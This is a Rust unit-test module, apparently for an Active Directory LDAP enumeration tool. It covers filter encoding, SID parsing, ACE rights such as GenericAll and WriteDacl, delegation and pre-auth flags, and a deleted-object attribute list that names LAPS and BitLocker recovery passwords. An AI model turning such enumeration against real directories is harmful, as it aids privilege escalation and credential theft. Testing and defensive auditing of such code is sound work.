        assert_eq!(domain_to_base_dn("corp.local"), "DC=corp,DC=local");
    }

    #[test]
    fn test_domain_to_base_dn_triple() {
        assert_eq!(domain_to_base_dn("one.two.three"), "DC=one,DC=two,DC=three");
    }

    #[test]
    fn test_domain_to_base_dn_empty() {
        // split(".") on empty string yields [""] -> DC=
        assert_eq!(domain_to_base_dn(""), "DC=");
    }

    // -- ldap_rc_to_string --

    #[test]
    fn test_ldap_rc_to_string_success() {
        assert_eq!(ldap_rc_to_string(0), "Success");
    }

    #[test]
    fn test_ldap_rc_to_string_known() {
        assert_eq!(ldap_rc_to_string(49), "Invalid credentials");
        assert_eq!(ldap_rc_to_string(32), "No such object");
        assert_eq!(ldap_rc_to_string(50), "Insufficient access rights");
        assert_eq!(ldap_rc_to_string(53), "Unwilling to perform");
        assert_eq!(ldap_rc_to_string(68), "Entry already exists");
    }

    #[test]
    fn test_ldap_rc_to_string_unknown() {
        assert_eq!(ldap_rc_to_string(999), "Unknown error");
    }

    // -- LDAP filter encoder --

    #[test]
    fn test_encode_ldap_filter_present() {
        let result = encode_ldap_filter("objectClass");
        // Present filter tag 0x87
        assert_eq!(result[0], 0x87);
        let expected_len = "objectClass".len();
        assert_eq!(result[1], expected_len as u8);
    }

    #[test]
    fn test_encode_ldap_filter_equality() {
        let result = encode_ldap_filter("(sAMAccountName=testuser)");
        // Equality filter is [APPLICATION 3] = 0xA3
        assert_eq!(result[0], 0xA3);
        // Content should contain two OCTET STRINGs
        assert!(result.windows(7).any(|w| w == b"sAMAcco"));
        assert!(result.windows(8).any(|w| w == b"testuser"));
    }

    #[test]
    fn test_encode_ldap_filter_and() {
        let result = encode_ldap_filter("(&(a=b)(c=d))");
        assert_eq!(result[0], 0xA0); // AND tag
    }

    #[test]
    fn test_encode_ldap_filter_or() {
        let result = encode_ldap_filter("(|(a=b)(c=d))");
        assert_eq!(result[0], 0xA1); // OR tag
    }

    #[test]
    fn test_encode_ldap_filter_not() {
        let result = encode_ldap_filter("(!(a=b))");
        assert_eq!(result[0], 0xA2); // NOT tag
    }

    #[test]
    fn test_encode_ldap_filter_wildcard() {
        let result = encode_ldap_filter("(name=*)");
        assert_eq!(result[0], 0x87); // Present filter
    }

    #[test]
    fn test_encode_ldap_filter_no_parens() {
        // Bare attribute treated as presence
        let result = encode_ldap_filter("objectClass");
        assert_eq!(result[0], 0x87);
    }

    #[test]
    fn test_split_ldap_filter_list() {
        let result = split_ldap_filter_list("(a=b)(c=d)");
        assert_eq!(result, vec!["(a=b)".to_string(), "(c=d)".to_string()]);
    }

    #[test]
    fn test_split_ldap_filter_list_nested() {
        let result = split_ldap_filter_list("(&(a=b)(c=d))");
        assert_eq!(result, vec!["(&(a=b)(c=d))".to_string()]);
    }

    #[test]
    fn test_split_ldap_filter_list_empty() {
        let result = split_ldap_filter_list("");
        assert!(result.is_empty());
    }

    #[test]
    fn test_encode_extensible_filter_basic() {
        let result = encode_extensible_filter("attr", "value");
        // Extensible match = [APPLICATION 9] = 0xA9
        assert_eq!(result[0], 0xA9);
    }

    #[test]
    fn test_encode_extensible_filter_with_oid() {
        let result = encode_extensible_filter("attr:1.2.3.4.5", "val");
        assert_eq!(result[0], 0xA9);
        // Should include matchingRule (0x81) and type (0x82) and matchValue (0x83)
        assert!(result.contains(&0x81));
        assert!(result.contains(&0x82));
        assert!(result.contains(&0x83));
    }

    // -- LDAP message builders --

    #[test]
    fn test_build_bind_sasl_structure() {
        let mut scratch = Vec::new();
        let result = build_bind_sasl(&mut scratch, 1, "GSS-SPNEGO", &[0x01, 0x02]);
        // Outer should be SEQUENCE (0x30)
        assert_eq!(result[0], 0x30);
    }

    #[test]
    fn test_build_search_request_structure() {
        let result = build_search_request(
            1,
            "DC=corp,DC=local",
            "(objectClass=user)",
            &["sAMAccountName"],
        );
        assert_eq!(result[0], 0x30);
        // Contains APPLICATION 3 (0x63) for SearchRequest
        assert!(result.contains(&0x63));
    }

    #[test]
    fn test_build_search_request_multiple_attrs() {
        let result = build_search_request(1, "DC=test", "(cn=*)", &["cn", "sn", "mail"]);
        assert!(result.contains(&0x63));
    }

    // -- LDAP response classification --

    #[test]
    fn test_classify_ldap_message_too_short() {
        assert_eq!(classify_ldap_message(&[0x00]), LdapMsgKind::Other);
    }

    // -- parse_bind_response_result --

    #[test]
    fn test_parse_bind_response_rc_success() {
        // Build a minimal BindResponse: LDAPMessage SEQUENCE { msgID, BindResponse [APP 1] }
        // BindResponse [APP 1]: resultCode ENUMERATED(0), matchedDN "", diagnosticMessage ""
        let inner = {
            let mut b = Vec::new();
            b.extend_from_slice(&ber_enumerated(0)); // resultCode = Success
            b.extend_from_slice(&ber_octet_string(b"")); // matchedDN
            b.extend_from_slice(&ber_octet_string(b"")); // diagnosticMessage
            ber_tlv(0x61, &b) // [APPLICATION 1]
        };
        let msg = {
            let mut m = Vec::new();
            m.extend_from_slice(&ber_integer(1)); // msgID
            m.extend_from_slice(&inner);
            ber_sequence(&m)
        };
        assert_eq!(parse_bind_response_result(&msg).0, 0);
    }

    #[test]
    fn test_parse_bind_response_rc_failure() {
        let inner = {
            let mut b = Vec::new();
            b.extend_from_slice(&ber_enumerated(49)); // invalidCredentials
            b.extend_from_slice(&ber_octet_string(b""));
            b.extend_from_slice(&ber_octet_string(b""));
            ber_tlv(0x61, &b)
        };
        let msg = {
            let mut m = Vec::new();
            m.extend_from_slice(&ber_integer(1));
            m.extend_from_slice(&inner);
            ber_sequence(&m)
        };
        assert_eq!(parse_bind_response_result(&msg).0, 49);
    }

    #[test]
    fn test_parse_bind_response_rc_garbage() {
        assert_eq!(parse_bind_response_result(&[0x00, 0x01, 0x02]).0, 80);
    }

    // -- parse_bind_response_sasl --

    #[test]
    fn test_parse_bind_response_sasl_success() {
        // BindResponse [APP 1] with resultCode=0 and serverSaslCreds=[7](bytes)
        let inner = {
            let mut b = Vec::new();
            b.extend_from_slice(&ber_enumerated(0)); // rc=0
            b.extend_from_slice(&ber_octet_string(b"")); // matchedDN
            b.extend_from_slice(&ber_octet_string(b"")); // diagnosticMessage
            b.extend_from_slice(&ber_tlv(0x87, b"test_credentials")); // serverSaslCreds
            ber_tlv(0x61, &b)
        };
        let msg = {
            let mut m = Vec::new();
            m.extend_from_slice(&ber_integer(1));
            m.extend_from_slice(&inner);
            ber_sequence(&m)
        };
        let result = parse_bind_response_sasl(&msg);
        assert!(result.is_ok());
        assert_eq!(result.unwrap(), b"test_credentials");
    }

    #[test]
    fn test_parse_bind_response_sasl_no_creds() {
        let inner = {
            let mut b = Vec::new();
            b.extend_from_slice(&ber_enumerated(0));
            b.extend_from_slice(&ber_octet_string(b""));
            b.extend_from_slice(&ber_octet_string(b""));
            ber_tlv(0x61, &b)
        };
        let msg = {
            let mut m = Vec::new();
            m.extend_from_slice(&ber_integer(1));
            m.extend_from_slice(&inner);
            ber_sequence(&m)
        };
        assert!(parse_bind_response_sasl(&msg).is_err());
    }

    #[test]
    fn test_parse_bind_response_sasl_too_short() {
        assert!(parse_bind_response_sasl(&[]).is_err());
    }

    // -- SID parsing --

    #[test]
    fn test_parse_sid_standard() {
        // S-1-5-21-12345-67890-500
        // Revision=1, SubCount=6, Authority=5, subs=[21,12345,67890,...500]
        let mut raw = vec![1, 6, 0, 0, 0, 0, 0, 5]; // rev, count, authority (5)
        for sub in &[21u32, 12345, 67890, 0, 500] {
            raw.extend_from_slice(&sub.to_le_bytes());
        }
        let sid = parse_sid(&raw);
        assert_eq!(sid, "S-1-5-21-12345-67890-0-500");
    }

    #[test]
    fn test_parse_sid_world() {
        // S-1-1-0 (World)
        let raw = vec![1, 1, 0, 0, 0, 0, 0, 1, 0, 0, 0, 0];
        assert_eq!(parse_sid(&raw), "S-1-1-0");
    }

    #[test]
    fn test_parse_sid_too_short() {
        assert_eq!(parse_sid(&[1, 0]), "S-1-0-0");
    }

    #[test]
    fn test_parse_sid_null() {
        assert_eq!(parse_sid(&[]), "S-1-0-0");
    }

    // -- GUID formatting --

    #[test]
    fn test_format_guid_known() {
        // bytes 0..16 = [0, 1, 2, 3, 4, 5, 6, 7, 8, 9, 0x0a, 0x0b, 0x0c, 0x0d, 0x0e, 0x0f]
        let bytes: Vec<u8> = (0..16).map(|i| i as u8).collect();
        let guid = format_guid(&bytes);
        // bytes 0-3 LE: 0x03020100 -> "03020100"
        // bytes 4-5 LE: 0x0504 -> "0504"
        // bytes 6-7 LE: 0x0706 -> "0706"
        // bytes 8-15 raw: 08 09 0a 0b 0c 0d 0e 0f
        assert_eq!(guid, "03020100-0504-0706-0809-0a0b0c0d0e0f");
    }

    #[test]
    fn test_format_guid_too_short() {
        assert_eq!(
            format_guid(&[0; 15]),
            "00000000-0000-0000-0000-000000000000"
        );
    }

    #[test]
    fn test_format_guid_empty() {
        assert_eq!(format_guid(&[]), "00000000-0000-0000-0000-000000000000");
    }

    // -- AceEntry methods --

    #[test]
    fn test_ace_is_generic_all() {
        let ace = AceEntry {
            ace_type: AceType::AccessAllowed,
            ace_flags: 0,
            access_mask: 0x10000000, // GenericAll flag
            trustee_sid: "S-1-1-0".into(),
            object_type: None,
            inherited_object_type: None,
        };
        assert!(ace.is_generic_all());
        assert!(!ace.is_write_dacl());
    }

    #[test]
    fn test_ace_is_generic_all_full_mask() {
        let ace = AceEntry {
            ace_type: AceType::AccessAllowed,
            ace_flags: 0,
            access_mask: 0x000F01FF, // Full control (non-generic)
            trustee_sid: "S-1-1-0".into(),
            object_type: None,
            inherited_object_type: None,
        };
        assert!(ace.is_generic_all());
    }

    #[test]
    fn test_ace_is_write_dacl() {
        let ace = AceEntry {
            ace_type: AceType::AccessAllowed,
            ace_flags: 0,
            access_mask: 0x00040000,
            trustee_sid: "S-1-5-21-500".into(),
            object_type: None,
            inherited_object_type: None,
        };
        assert!(ace.is_write_dacl());
    }

    #[test]
    fn test_ace_is_write_owner() {
        let ace = AceEntry {
            ace_type: AceType::AccessAllowed,
            ace_flags: 0,
            access_mask: 0x00080000,
            trustee_sid: "S-1-1-0".into(),
            object_type: None,
            inherited_object_type: None,
        };
        assert!(ace.is_write_owner());
    }

    #[test]
    fn test_ace_is_generic_write() {
        let ace = AceEntry {
            ace_type: AceType::AccessAllowed,
            ace_flags: 0,
            access_mask: 0x40000000,
            trustee_sid: "S-1-1-0".into(),
            object_type: None,
            inherited_object_type: None,
        };
        assert!(ace.is_generic_write());
    }

    #[test]
    fn test_ace_is_extended_right() {
        let ace = AceEntry {
            ace_type: AceType::AccessAllowed,
            ace_flags: 0,
            access_mask: 0x00000100,
            trustee_sid: "S-1-1-0".into(),
            object_type: None,
            inherited_object_type: None,
        };
        assert!(ace.is_extended_right());
    }

    #[test]
    fn test_ace_is_write_prop() {
        let ace = AceEntry {
            ace_type: AceType::AccessAllowed,
            ace_flags: 0,
            access_mask: 0x00000020,
            trustee_sid: "S-1-1-0".into(),
            object_type: None,
            inherited_object_type: None,
        };
        assert!(ace.is_write_prop());
    }

    #[test]
    fn test_ace_no_permissions() {
        let ace = AceEntry {
            ace_type: AceType::AccessDenied,
            ace_flags: 0,
            access_mask: 0,
            trustee_sid: "S-1-0-0".into(),
            object_type: None,
            inherited_object_type: None,
        };
        assert!(!ace.is_generic_all());
        assert!(!ace.is_write_dacl());
        assert!(!ace.is_write_owner());
        assert!(!ace.is_generic_write());
        assert!(!ace.is_extended_right());
        assert!(!ace.is_write_prop());
    }

    // -- Enum from_raw --

    #[test]
    fn test_trust_direction_from_raw() {
        assert_eq!(TrustDirection::from_raw(0), TrustDirection::Disabled);
        assert_eq!(TrustDirection::from_raw(1), TrustDirection::Inbound);
        assert_eq!(TrustDirection::from_raw(2), TrustDirection::Outbound);
        assert_eq!(TrustDirection::from_raw(3), TrustDirection::Bidirectional);
        assert_eq!(TrustDirection::from_raw(99), TrustDirection::Unknown(99));
    }

    #[test]
    fn test_trust_type_from_raw() {
        assert_eq!(TrustType::from_raw(1), TrustType::Downlevel);
        assert_eq!(TrustType::from_raw(2), TrustType::Uplevel);
        assert_eq!(TrustType::from_raw(3), TrustType::Mit);
        assert_eq!(TrustType::from_raw(4), TrustType::Dce);
        assert_eq!(TrustType::from_raw(99), TrustType::Unknown(99));
    }

    #[test]
    fn test_ace_type_from_raw() {
        assert_eq!(AceType::from_raw(0x00), AceType::AccessAllowed);
        assert_eq!(AceType::from_raw(0x01), AceType::AccessDenied);
        assert_eq!(AceType::from_raw(0x05), AceType::AccessAllowedObject);
        assert_eq!(AceType::from_raw(0x06), AceType::AccessDeniedObject);
        assert_eq!(AceType::from_raw(0xFF), AceType::Unknown(0xFF));
    }

    // -- TrustFlags --

    #[test]
    fn test_trust_flags_describe_none() {
        assert_eq!(trust_flags::describe(0), vec!["NONE"]);
    }

    #[test]
    fn test_trust_flags_describe_non_transitive() {
        let flags = trust_flags::describe(1);
        assert!(flags.contains(&"NON_TRANSITIVE"));
    }

    #[test]
    fn test_trust_flags_describe_multiple() {
        let flags = trust_flags::describe(0x0088); // FOREST_TRANSITIVE | USES_RC4_ENCRYPTION
        assert!(flags.contains(&"FOREST_TRANSITIVE"));
        assert!(flags.contains(&"RC4"));
    }

    #[test]
    fn test_trust_flags_describe_all() {
        let all = trust_flags::describe(
            0x0001 | 0x0002 | 0x0004 | 0x0008 | 0x0010 | 0x0020 | 0x0040 | 0x0080 | 0x0100 | 0x0400,
        );
        assert_eq!(all.len(), 10);
        assert!(all.contains(&"NON_TRANSITIVE"));
        assert!(all.contains(&"AES"));
        assert!(all.contains(&"PIM"));
    }

    // -- UAC constants --

    #[test]
    fn test_uac_constants() {
        assert_eq!(UAC_ACCOUNT_DISABLE, 0x0002);
        assert_eq!(UAC_DONT_REQ_PREAUTH, 0x400000);
        assert_eq!(UAC_TRUSTED_FOR_DELEGATION, 0x80000);
        assert_eq!(UAC_TRUSTED_TO_AUTH_FOR_DELEGATION, 0x1000000);
        assert_eq!(UAC_DONT_EXPIRE_PASSWORD, 0x10000);
        assert_eq!(UAC_NORMAL_ACCOUNT, 0x0200);
        assert_eq!(UAC_WORKSTATION_TRUST, 0x1000);
        assert_eq!(UAC_SERVER_TRUST, 0x2000);
    }

    // -- Control builders --

    #[test]
    fn test_build_paged_results_control_structure() {
        let ctrl = build_paged_results_control(500, &[]);
        assert_eq!(ctrl.ctype, PAGED_RESULTS_OID);
        assert!(ctrl.crit);
        assert!(ctrl.val.is_some());
    }

    #[test]
    fn test_build_sd_flags_control_structure() {
        let ctrl = build_sd_flags_control(0x05);
        assert_eq!(ctrl.ctype, SD_FLAGS_OID);
        assert!(ctrl.crit);
        assert!(ctrl.val.is_some());
    }

    // -- parse_search_result_entry --

    #[test]
    fn test_parse_search_result_entry_basic() {
        // Build a SearchResultEntry [APPLICATION 4] = 0x64
        // SearchResultEntry ::= SEQUENCE {
        //     objectName   OCTET STRING,
        //     attributes   SEQUENCE OF SEQUENCE { type OCTET STRING, vals SET OF OCTET STRING }
        // }
        let attr = {
            let type_oct = ber_octet_string(b"cn");
            let val_oct = ber_octet_string(b"testuser");
            let vals = ber_tlv(0x31, &val_oct); // SET
            let mut seq = Vec::new();
            seq.extend_from_slice(&type_oct);
            seq.extend_from_slice(&vals);
            ber_sequence(&seq) // SEQUENCE { type, vals }
        };
        let dn_oct = ber_octet_string(b"CN=testuser,DC=corp,DC=local");
        let mut search_result = Vec::new();
        search_result.extend_from_slice(&dn_oct);
        search_result.extend_from_slice(&ber_sequence(&attr)); // SEQUENCE OF attribute
        let op = ber_tlv(0x64, &search_result); // [APPLICATION 4]

        let mut msg = Vec::new();
        msg.extend_from_slice(&ber_integer(1)); // msgID
        msg.extend_from_slice(&op);
        let full = ber_sequence(&msg);

        let entry = parse_search_result_entry(&full);
        assert!(entry.is_some());
        let entry = entry.unwrap();
        assert_eq!(entry.dn, "CN=testuser,DC=corp,DC=local");
        assert_eq!(entry.attrs.get("cn"), Some(&vec!["testuser".to_string()]));
    }

    #[test]
    fn test_parse_search_result_entry_invalid_tag() {
        let mut msg = Vec::new();
        msg.extend_from_slice(&ber_integer(1));
        msg.extend_from_slice(&ber_tlv(0x65, &[])); // wrong tag
        let full = ber_sequence(&msg);
        assert!(parse_search_result_entry(&full).is_none());
    }

    #[test]
    fn test_parse_search_result_entry_empty() {
        assert!(parse_search_result_entry(&[]).is_none());
    }

    // -- Security Descriptor parsing --

    /// Build a raw SID byte array: revision + subCount + authority(6 big-endian) + subs(LE)
    fn make_sid_bytes(revision: u8, authority: u64, sub_authorities: &[u32]) -> Vec<u8> {
        let mut b = vec![revision, sub_authorities.len() as u8];
        b.extend_from_slice(&authority.to_be_bytes()[2..]); // 6 bytes
        for sa in sub_authorities {
            b.extend_from_slice(&sa.to_le_bytes());
        }
        b
    }

    /// Build a simple ACCESS_ALLOWED_ACE (type 0x00) or ACCESS_DENIED_ACE (type 0x01)
    fn make_ace(type_: u8, flags: u8, mask: u32, sid_bytes: &[u8]) -> Vec<u8> {
        let mut ace = vec![type_, flags];
        let size = 4 + 4 + sid_bytes.len(); // header(4) + mask(4) + sid
        ace.extend_from_slice(&(size as u16).to_le_bytes());
        ace.extend_from_slice(&mask.to_le_bytes());
        ace.extend_from_slice(sid_bytes);
        ace
    }

    /// Build an ACL header + ACEs
    fn make_dacl(aces: &[Vec<u8>]) -> Vec<u8> {
        let mut dacl = vec![2u8, 0, 0, 0, 0, 0, 0, 0]; // rev, sbz, size, count, sbz2
        for ace in aces {
            dacl.extend_from_slice(ace);
        }
        let total_size = dacl.len() as u16;
        dacl[2..4].copy_from_slice(&total_size.to_le_bytes());
        dacl[4..6].copy_from_slice(&(aces.len() as u16).to_le_bytes());
        dacl
    }

    /// Build a complete SECURITY_DESCRIPTOR_RELATIVE
    fn make_sd(owner_sid: Option<&[u8]>, dacl: Option<&[u8]>) -> Vec<u8> {
        let mut sd = vec![1u8, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0];
        let mut offset = 20u32;
        // Owner
        if let Some(owner) = owner_sid {
            sd[4..8].copy_from_slice(&offset.to_le_bytes());
            sd.extend_from_slice(owner);
            offset += owner.len() as u32;
        }
        // DACL
        if let Some(acl) = dacl {
            sd[16..20].copy_from_slice(&offset.to_le_bytes());
            sd[2..4].copy_from_slice(&0x0004u16.to_le_bytes()); // SE_DACL_PRESENT
            sd.extend_from_slice(acl);
        }
        sd
    }

    #[test]
    fn test_parse_security_descriptor_too_short() {
        let result = parse_security_descriptor(&[0; 19]);
        assert!(result.is_err());
    }

    #[test]
    fn test_parse_security_descriptor_no_dacl() {
        let sd = vec![
            1, 0, 0, 0, // revision, sbz1, control=0 (no DACL)
            0, 0, 0, 0, // owner = 0
            0, 0, 0, 0, // group = 0
            0, 0, 0, 0, // sacl = 0
            0, 0, 0, 0, // dacl = 0
        ];
        let (owner, aces) = parse_security_descriptor(&sd).unwrap();
        assert_eq!(owner, "S-1-0-0");
        assert!(aces.is_empty());
    }

    #[test]
    fn test_parse_security_descriptor_empty_dacl() {
        let dacl = make_dacl(&[]);
        let owner = make_sid_bytes(1, 5, &[21, 500]);
        let sd = make_sd(Some(&owner), Some(&dacl));
        let (owner_sid, aces) = parse_security_descriptor(&sd).unwrap();
        assert!(owner_sid.contains("500"));
        assert!(aces.is_empty());
    }

    #[test]
    fn test_parse_security_descriptor_single_ace() {
        let world_sid = make_sid_bytes(1, 1, &[0]); // S-1-1-0
        let ace = make_ace(0x00, 0, 0x10000000, &world_sid); // ACCESS_ALLOWED + GenericAll
        let dacl = make_dacl(&[ace]);
        let admin_sid = make_sid_bytes(1, 5, &[21, 12345, 67890, 500]); // S-1-5-21-12345-67890-500
        let sd = make_sd(Some(&admin_sid), Some(&dacl));
        let (owner, aces) = parse_security_descriptor(&sd).unwrap();
        assert_eq!(owner, "S-1-5-21-12345-67890-500");
        assert_eq!(aces.len(), 1);
        assert_eq!(aces[0].ace_type, AceType::AccessAllowed);
        assert_eq!(aces[0].trustee_sid, "S-1-1-0");
        assert!(aces[0].is_generic_all());
    }

    #[test]
    fn test_parse_security_descriptor_multiple_aces() {
        let world_sid = make_sid_bytes(1, 1, &[0]);
        let admin_sid = make_sid_bytes(1, 5, &[21, 500]);
        let ace_allow = make_ace(0x00, 0, 0x00040000, &world_sid); // WriteDacl
        let ace_deny = make_ace(0x01, 0, 0x00080000, &admin_sid); // WriteOwner
        let dacl = make_dacl(&[ace_allow, ace_deny]);
        let sd = make_sd(Some(&world_sid), Some(&dacl));
        let (_, aces) = parse_security_descriptor(&sd).unwrap();
        assert_eq!(aces.len(), 2);
        assert_eq!(aces[0].ace_type, AceType::AccessAllowed);
        assert!(aces[0].is_write_dacl());
        assert_eq!(aces[1].ace_type, AceType::AccessDenied);
        assert_eq!(aces[1].trustee_sid, "S-1-5-21-500");
        assert!(aces[1].is_write_owner());
    }

    #[test]
    fn test_parse_security_descriptor_object_ace() {
        // ACCESS_ALLOWED_OBJECT_ACE type=0x05 with ObjectType GUID
        let user_sid = make_sid_bytes(1, 5, &[21, 1001]);
        let obj_guid: [u8; 16] = [
            0x70, 0x95, 0x29, 0x00, 0x6d, 0x24, 0xd0, 0x11, 0xa7, 0x68, 0x00, 0xaa, 0x00, 0x6e,
            0x05, 0x29,
        ]; // ForceChangePassword GUID
        let mut ace: Vec<u8> = vec![
            0x05, // AccessAllowedObject
            0x00, // flags
            0x34, 0x00, // size = 52 (4+4+4+16+16+8)
        ];
        ace.extend_from_slice(&0x00000100u32.to_le_bytes()); // ControlAccess
        ace.extend_from_slice(&0x00000001u32.to_le_bytes()); // ObjectFlags: has ObjectType
        ace.extend_from_slice(&obj_guid); // ObjectType GUID
        ace.extend_from_slice(&user_sid); // Trustee SID
        let actual_size = ace.len() as u16;
        ace[2..4].copy_from_slice(&actual_size.to_le_bytes());

        let dacl = make_dacl(&[ace]);
        let sd = make_sd(Some(&user_sid), Some(&dacl));
        let (_, aces) = parse_security_descriptor(&sd).unwrap();
        assert_eq!(aces.len(), 1);
        assert_eq!(aces[0].ace_type, AceType::AccessAllowedObject);
        assert!(aces[0].is_extended_right());
        assert!(aces[0].object_type.is_some());
        assert_eq!(aces[0].trustee_sid, "S-1-5-21-1001");
    }

    #[test]
    fn test_parse_security_descriptor_no_owner() {
        let world_sid = make_sid_bytes(1, 1, &[0]);
        let ace = make_ace(0x00, 0, 1, &world_sid);
        let dacl = make_dacl(&[ace]);
        // Set owner offset = 0
        let mut sd = make_sd(Some(&[]), Some(&dacl));
        sd[4..8].copy_from_slice(&0u32.to_le_bytes()); // no owner
        let (owner, aces) = parse_security_descriptor(&sd).unwrap();
        assert_eq!(owner, "S-1-0-0");
        assert_eq!(aces.len(), 1);
    }

    #[test]
    fn test_parse_security_descriptor_unknown_ace_skipped() {
        let world_sid = make_sid_bytes(1, 1, &[0]);
        let ace_known = make_ace(0x00, 0, 0x10000000, &world_sid);
        let ace_unknown: Vec<u8> = vec![0xFF, 0x00, 0x08, 0x00, 0xAA, 0xBB, 0xCC, 0xDD];
        let dacl = make_dacl(&[ace_known, ace_unknown]);
        let sd = make_sd(Some(&world_sid), Some(&dacl));
        let (_, aces) = parse_security_descriptor(&sd).unwrap();
        assert_eq!(aces.len(), 1);
        assert_eq!(aces[0].trustee_sid, "S-1-1-0");
    }
}

#[cfg(test)]
mod tombstone_tests {
    use super::*;

    #[test]
    fn original_dn_from_tombstone_joins_parent() {
        assert_eq!(
            original_dn_from_tombstone(
                "CN=svc_test\0ADEL:5ad162c9-97b1-4a90-a17c-5c2aedb7d1e3,CN=Deleted Objects,DC=corp,DC=local",
                "OU=Users,DC=corp,DC=local"
            )
            .unwrap(),
            "CN=svc_test,OU=Users,DC=corp,DC=local"
        );
        assert!(original_dn_from_tombstone("CN=no-marker,DC=corp", "OU=Users").is_none());
        assert!(original_dn_from_tombstone("CN=x\0ADEL:g", "").is_none());
    }

    #[test]
    fn tombstone_guid_extracts_suffix() {
        assert_eq!(
            tombstone_guid("svc_test:5ad162c9-97b1-4a90-a17c-5c2aedb7d1e3"),
            Some("5ad162c9-97b1-4a90-a17c-5c2aedb7d1e3")
        );
        assert_eq!(tombstone_guid("no-colon"), None);
        assert_eq!(tombstone_guid("name:"), None);
    }

    #[test]
    fn search_entry_attr_is_case_insensitive() {
        let mut attrs = std::collections::HashMap::new();
        attrs.insert("samaccountname".to_string(), vec!["alice".to_string()]);
        let entry = SearchEntry {
            dn: "CN=alice,DC=corp".to_string(),
            attrs,
            bin_attrs: std::collections::HashMap::new(),
        };
        assert_eq!(
            search_entry_attr(&entry, "sAMAccountName").as_deref(),
            Some("alice")
        );
        assert!(search_entry_attr(&entry, "description").is_none());
    }

    #[test]
    fn deleted_object_attrs_cover_laps_and_bitlocker() {
        assert!(DELETED_OBJECT_ATTRS.contains(&"ms-Mcs-AdmPwd"));
        assert!(DELETED_OBJECT_ATTRS.contains(&"msLAPS-Password"));
        assert!(DELETED_OBJECT_ATTRS.contains(&"msFVE-RecoveryPassword"));
        assert_eq!(SHOW_DELETED_OID, "1.2.840.113556.1.4.417");
    }
}
